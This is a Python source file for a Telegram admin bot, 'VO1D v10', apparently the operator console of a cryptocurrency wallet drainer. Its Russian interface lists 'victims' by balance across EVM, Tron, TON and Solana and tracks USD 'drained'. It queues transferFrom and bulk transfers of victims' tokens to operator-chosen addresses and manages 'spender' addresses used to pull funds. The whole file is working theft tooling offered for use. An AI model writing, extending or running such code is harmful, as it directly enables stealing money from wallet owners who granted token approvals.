# bot/handlers.py — VO1D v10 handlers
import json
from aiogram import Router, F
from aiogram.filters import Command
from aiogram.types import Message, CallbackQuery
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.enums import ParseMode

from config import ADMIN_ID, NETWORKS
from db import DB
from keyboards import (
    main_menu, networks_kb, victims_kb, victim_kb,
    back_menu, settings_kb, spenders_kb, queue_kb, queue_item_kb,
    help_kb, confirm_kb, dash_kb
)
from scanner import read_all_balances

router = Router()
db: DB = None


class Withdraw(StatesGroup):
    waiting_address = State()


class BulkWithdraw(StatesGroup):
    waiting_address = State()


class Spender(StatesGroup):
    waiting_address = State()


class Threshold(StatesGroup):
    waiting_value = State()


def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID


def detect_addr(a: str):
    if not a:
        return None
    a = a.strip()
    if a.startswith("0x") and len(a) == 42:
        return "evm"
    if a.startswith("T") and len(a) == 34:
        return "tron"
    if a.startswith("EQ") or a.startswith("UQ"):
        return "ton"
    if 32 <= len(a) <= 44 and not a.startswith("0x"):
        return "solana"
    return None


KIND_TO_CHAIN = {"evm": "1", "tron": "tron", "ton": "ton", "solana": "solana"}


# =========================================================
# /start
# =========================================================
@router.message(Command("start"))
async def cmd_start(m: Message):
    if not is_admin(m.from_user.id):
        return
    await m.answer(
        "🟣 <b>VO1D — Admin</b>\n\n"
        "EVM · Tron · TON · Solana\n\n"
        "Выбери раздел:",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )


# =========================================================
# menu
# =========================================================
@router.callback_query(F.data == "menu")
async def cb_menu(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    await state.clear()
    await c.message.edit_text(
        "🟣 <b>VO1D — Admin</b>\n\nВыбери раздел:",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


# =========================================================
# dashboard
# =========================================================
@router.callback_query(F.data == "dash")
async def cb_dash(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    s = await db.stats()
    paused = await db.is_paused()
    text = (
        "📊 <b>ДАШБОРД</b>\n\n"
        f"👤 Жертв: <code>{s['total']}</code>\n"
        f"🆕 За 24ч: <code>{s['today']}</code>\n"
        f"✅ Выведено: <code>{s['drained']}</code>\n"
        f"⏳ В очереди: <code>{s['pending']}</code>\n"
        f"💵 Выведено USD: <code>${s['usd_drained']:,.2f}</code>\n"
        f"💰 Всего USD: <code>${s['usd_all']:,.2f}</code>\n"
        f"⚙️ Воркер: <b>{'⏸ ПАУЗА' if paused else '▶️ РАБОТАЕТ'}</b>"
    )
    await c.message.edit_text(text, reply_markup=dash_kb(), parse_mode=ParseMode.HTML)
    await c.answer()


# =========================================================
# networks
# =========================================================
@router.callback_query(F.data == "networks")
async def cb_networks(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    await c.message.edit_text(
        "🌐 <b>Выбери сеть:</b>",
        reply_markup=networks_kb(),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


# =========================================================
# victims list
# =========================================================
@router.callback_query(F.data.startswith("victims:"))
async def cb_victims(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    chain = c.data.split(":")[1]
    cid = None if chain == "all" else chain
    rows = await db.top_victims(cid, limit=20)
    if not rows:
        await c.message.edit_text("Жертв нет.", reply_markup=back_menu())
        await c.answer()
        return
    title = "Все сети" if chain == "all" else NETWORKS.get(chain, chain)
    await c.message.edit_text(
        f"👤 <b>{title}</b> — {len(rows)}\n\nОтсортировано ↓ по балансу",
        reply_markup=victims_kb(rows, chain),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


# =========================================================
# victim card
# =========================================================
@router.callback_query(F.data.startswith("victim:"))
async def cb_victim(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    vid = int(c.data.split(":")[1])
    v, _ = await db.victim_by_id(vid)
    if not v:
        await c.answer("Не найдена", show_alert=True)
        return

    chain = v["chain_id"]
    balances = await read_all_balances(chain, v["address"])
    await db.replace_assets(vid, balances)
    total = sum(b["usd"] for b in balances)
    await db.update_balance(vid, total)

    lines = [
        f"👤 <b>{v['address']}</b>",
        f"🌐 {NETWORKS.get(chain, chain)}",
        f"💰 <b>${total:,.2f}</b>",
        f"📌 {v['status']}",
        "",
        "<b>Активы:</b>",
    ]
    if balances:
        for b in sorted(balances, key=lambda x: -x["usd"]):
            lines.append(f"💠 {b['symbol']}: {b['amount']:,.4f} (${b['usd']:,.2f})")
    else:
        lines.append("— пусто")

    await c.message.edit_text(
        "\n".join(lines),
        reply_markup=victim_kb(vid, [{"symbol": b["symbol"], "amount": b["amount"]} for b in balances], chain),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


# =========================================================
# withdraw one token
# =========================================================
@router.callback_query(F.data.startswith("withdraw:"))
async def cb_withdraw(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    _, vid, sym = c.data.split(":")
    await state.update_data(vid=int(vid), symbol=sym, bulk=False)
    await state.set_state(Withdraw.waiting_address)
    await c.message.answer(f"💸 <b>{sym}</b>\n\nОтправь адрес получателя:")
    await c.answer()


@router.message(Withdraw.waiting_address)
async def msg_address(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    addr = m.text.strip()
    kind = detect_addr(addr)
    if not kind:
        await m.answer("❌ Адрес не распознан. EVM 0x / Tron T / TON EQ / Solana base58.")
        return
    data = await state.get_data()
    v, _ = await db.victim_by_id(data["vid"])
    if not v:
        await state.clear()
        return
    await db.enqueue(data["vid"], v["chain_id"], "transferFrom", {
        "to": addr, "symbol": data["symbol"], "to_kind": kind
    })
    await db.set_status(data["vid"], "queued")
    await state.clear()
    await m.answer(
        f"✅ В очередь:\n{data['symbol']}\n→ <code>{addr}</code> ({kind})",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )


# =========================================================
# withdraw all
# =========================================================
@router.callback_query(F.data.startswith("withdraw_all:"))
async def cb_withdraw_all(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    vid = int(c.data.split(":")[1])
    await state.update_data(vid=vid, bulk=True)
    await state.set_state(BulkWithdraw.waiting_address)
    await c.message.answer("🚀 <b>Вывод ВСЕХ токенов</b>\n\nОтправь адрес получателя:")
    await c.answer()


@router.message(BulkWithdraw.waiting_address)
async def msg_bulk(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    addr = m.text.strip()
    kind = detect_addr(addr)
    if not kind:
        await m.answer("❌ Адрес не распознан.")
        return
    data = await state.get_data()
    v, _ = await db.victim_by_id(data["vid"])
    if not v:
        await state.clear()
        return
    balances = await read_all_balances(v["chain_id"], v["address"])
    syms = [b["symbol"] for b in balances]
    if not syms:
        await m.answer("У жертвы нет активов.")
        await state.clear()
        return
    await db.enqueue(data["vid"], v["chain_id"], "bulkTransfer", {"to": addr, "symbols": syms})
    await db.set_status(data["vid"], "queued_bulk")
    await state.clear()
    await m.answer(
        f"✅ bulk: {len(syms)} токенов → <code>{addr}</code>",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )


# =========================================================
# scan
# =========================================================
@router.callback_query(F.data == "scan")
async def cb_scan(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    rows = await db.victims_for_scan(50)
    n = 0
    for r in rows:
        try:
            b = await read_all_balances(r["chain_id"], r["address"])
            await db.update_balance(r["id"], sum(x["usd"] for x in b))
            await db.replace_assets(r["id"], b)
            n += 1
        except Exception:
            pass
    await c.message.edit_text(
        f"✅ Просканировано: {n}",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


# =========================================================
# spenders
# =========================================================
@router.callback_query(F.data == "spender")
async def cb_spender(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    sp = await db.list_spenders()
    lines = ["💰 <b>Адреса вывода</b>", ""]
    if sp:
        for s in sp:
            mark = "🟢" if s["active"] else "⚪"
            lines.append(
                f"{mark} {NETWORKS.get(s['chain_id'], s['chain_id'])}: "
                f"<code>{s['address']}</code>"
            )
    else:
        lines.append("— не заданы")
    await c.message.edit_text(
        "\n".join(lines),
        reply_markup=spenders_kb(),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


@router.callback_query(F.data.startswith("set_spender:"))
async def cb_set_spender_kind(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    kind = c.data.split(":")[1]
    await state.update_data(kind=kind)
    await state.set_state(Spender.waiting_address)
    prompts = {
        "evm": "Отправь EVM-адрес (0x..., 42 символа)",
        "tron": "Отправь Tron-адрес (T..., 34 символа)",
        "ton": "Отправь TON-адрес (EQ... / UQ...)",
        "solana": "Отправь Solana-адрес (base58)",
    }
    await c.message.answer(prompts.get(kind, "Отправь адрес"))
    await c.answer()


@router.message(Spender.waiting_address)
async def msg_spender(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    addr = m.text.strip()
    data = await state.get_data()
    kind = data.get("kind") or detect_addr(addr)
    if not kind:
        await m.answer("❌ Адрес не распознан.")
        return
    chain = KIND_TO_CHAIN.get(kind, "1")
    await db.set_spender(addr, chain)
    await state.clear()
    await m.answer(
        f"✅ Spender сохранён:\n<code>{addr}</code>\nсеть: {kind}",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )


# =========================================================
# settings
# =========================================================
@router.callback_query(F.data == "settings")
async def cb_settings(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    th = await db.get_setting("threshold_usd", "0")
    paused = await db.is_paused()
    await c.message.edit_text(
        f"⚙️ <b>Настройки</b>\n\n"
        f"🎚 Порог: <code>${th}</code>\n"
        f"⏯ Воркер: <b>{'⏸ ПАУЗА' if paused else '▶️ РАБОТАЕТ'}</b>",
        reply_markup=settings_kb(),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


@router.callback_query(F.data == "set_threshold")
async def cb_set_threshold(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    await state.set_state(Threshold.waiting_value)
    await c.message.answer("Отправь число (USD, целое):")
    await c.answer()


@router.message(Threshold.waiting_value)
async def msg_threshold(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    try:
        val = int(m.text.strip())
        assert val >= 0
    except Exception:
        await m.answer("❌ Нужно целое неотрицательное число.")
        return
    await db.set_setting("threshold_usd", str(val))
    await state.clear()
    await m.answer(
        f"✅ Порог: <code>${val}</code>",
        reply_markup=main_menu(),
        parse_mode=ParseMode.HTML
    )


@router.callback_query(F.data == "pause_worker")
async def cb_pause(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    if await db.is_paused():
        await db.resume_worker()
        await c.answer("▶️ Воркер возобновлён")
    else:
        await db.pause_worker()
        await c.answer("⏸ Воркер поставлен на паузу")
    th = await db.get_setting("threshold_usd", "0")
    paused = await db.is_paused()
    await c.message.edit_text(
        f"⚙️ <b>Настройки</b>\n\n"
        f"🎚 Порог: <code>${th}</code>\n"
        f"⏯ Воркер: <b>{'⏸ ПАУЗА' if paused else '▶️ РАБОТАЕТ'}</b>",
        reply_markup=settings_kb(),
        parse_mode=ParseMode.HTML
    )


# =========================================================
# queue
# =========================================================
@router.callback_query(F.data == "queue")
async def cb_queue(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    items = await db.pending_queue()
    if not items:
        await c.message.edit_text("Очередь пуста.", reply_markup=back_menu())
        await c.answer()
        return
    await c.message.edit_text(
        "⏳ <b>Очередь (последние):</b>",
        reply_markup=queue_kb(items),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


@router.callback_query(F.data.startswith("queue_item:"))
async def cb_qitem(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    qid = int(c.data.split(":")[1])
    async with db.pool.acquire() as con:
        q = await con.fetchrow("SELECT * FROM queue WHERE id=$1", qid)
    if not q:
        await c.answer("Не найдено", show_alert=True)
        return
    await c.message.edit_text(
        f"⏳ <b>Очередь #{q['id']}</b>\n\n"
        f"victim_id: <code>{q['victim_id']}</code>\n"
        f"chain: <code>{q['chain_id']}</code>\n"
        f"action: <code>{q['action']}</code>\n"
        f"status: <code>{q['status']}</code>\n"
        f"attempts: <code>{q['attempts']}</code>\n"
        f"payload: <code>{q['payload']}</code>\n"
        f"tx: <code>{q['tx_hash'] or '—'}</code>",
        reply_markup=queue_item_kb(qid),
        parse_mode=ParseMode.HTML
    )
    await c.answer()


# =========================================================
# confirm (generic)
# =========================================================
@router.callback_query(F.data.startswith("confirm:"))
async def cb_confirm(c: CallbackQuery, state: FSMContext):
    if not is_admin(c.from_user.id):
        return
    action = c.data.split(":", 1)[1]
    if action == "clear_queue":
        async with db.pool.acquire() as con:
            await con.execute("DELETE FROM queue WHERE status='pending'")
        await c.message.edit_text("✅ Очередь очищена.", reply_markup=main_menu())
    else:
        await c.answer("Действие не распознано", show_alert=True)
    await state.clear()
    await c.answer()


# =========================================================
# help
# =========================================================
@router.callback_query(F.data == "help")
async def cb_help(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        return
    await c.message.edit_text(
        "❓ <b>Помощь</b>\n\n"
        "<b>Сети:</b> EVM (Ethereum, BSC, Polygon, Arbitrum, Base, OP, Avalanche, Linea, zkSync, Scroll), "
        "Tron (USDT TRC20), TON (USDT Jetton), Solana (USDT SPL).\n\n"
        "<b>Флоу:</b>\n"
        "1. /start → Жертвы → карточка\n"
        "2. Токен или «🚀 Вывести всё»\n"
        "3. Введи адрес получателя\n"
        "4. Очередь → воркер\n\n"
        "<b>Команды:</b>\n"
        "/top — топ по балансу\n"
        "/victim 0x... — карточка\n"
        "/spender 0x... — адрес вывода\n"
        "/queue — очередь\n"
        "/stats — дашборд\n"
        "/pause /resume — воркер",
        reply_markup=help_kb(),
        parse_mode=ParseMode.HTML
    )
    await c.answer()
